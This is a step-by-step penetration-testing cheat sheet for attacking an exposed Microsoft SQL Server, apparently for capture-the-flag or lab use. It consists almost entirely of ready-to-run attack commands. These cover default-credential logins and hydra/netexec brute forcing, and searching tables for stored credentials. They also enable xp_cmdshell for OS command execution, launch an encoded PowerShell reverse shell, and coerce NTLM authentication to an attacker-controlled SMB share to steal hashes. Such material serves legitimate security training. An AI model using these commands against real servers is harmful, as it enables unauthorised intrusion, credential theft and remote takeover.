# 💽 Port 1433 — MSSQL is Open

> Microsoft SQL Server — if you get access, you can often execute system commands.

---

## Step 1: Nmap Scripts
```bash
nmap -sC -sV -p1433 <TARGET>
nmap --script ms-sql-info,ms-sql-config,ms-sql-ntlm-info,ms-sql-brute -p1433 <TARGET>
```

## Step 2: Try Default/Known Credentials
```bash
# Common defaults
impacket-mssqlclient sa:''@<TARGET>
impacket-mssqlclient sa:'sa'@<TARGET>
impacket-mssqlclient sa:'password'@<TARGET>

# With domain auth
impacket-mssqlclient <DOMAIN>/<USER>:<PASS>@<TARGET> -windows-auth
```

## Step 3: Brute Force
```bash
hydra -L users.txt -P passwords.txt mssql://<TARGET>
netexec mssql <TARGET> -u users.txt -p passwords.txt
```

## Step 4: Enumerate the Database
```sql
-- List databases
SELECT name FROM sys.databases;

-- List tables
SELECT * FROM <DB>.INFORMATION_SCHEMA.TABLES;

-- Look for credentials
SELECT * FROM <DB>.dbo.users;
```

## Step 5: Command Execution (xp_cmdshell)
```sql
-- Enable xp_cmdshell
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;

-- Execute commands
EXEC xp_cmdshell 'whoami';
EXEC xp_cmdshell 'type C:\\Users\\Administrator\\Desktop\\flag.txt';

-- Reverse shell
EXEC xp_cmdshell 'powershell -e <BASE64_PAYLOAD>';
```

## Step 6: Steal NTLM Hash
```sql
-- Force the SQL server to authenticate to your SMB share
EXEC xp_dirtree '\\\\<ATTACKER_IP>\\share';
-- Catch with: impacket-smbserver share . -smb2support
```

> 📖 **Detailed notes:** [[MSSQL|Pentest-Notes-Protocols-And-Services-Ports-1433-Mssql]]
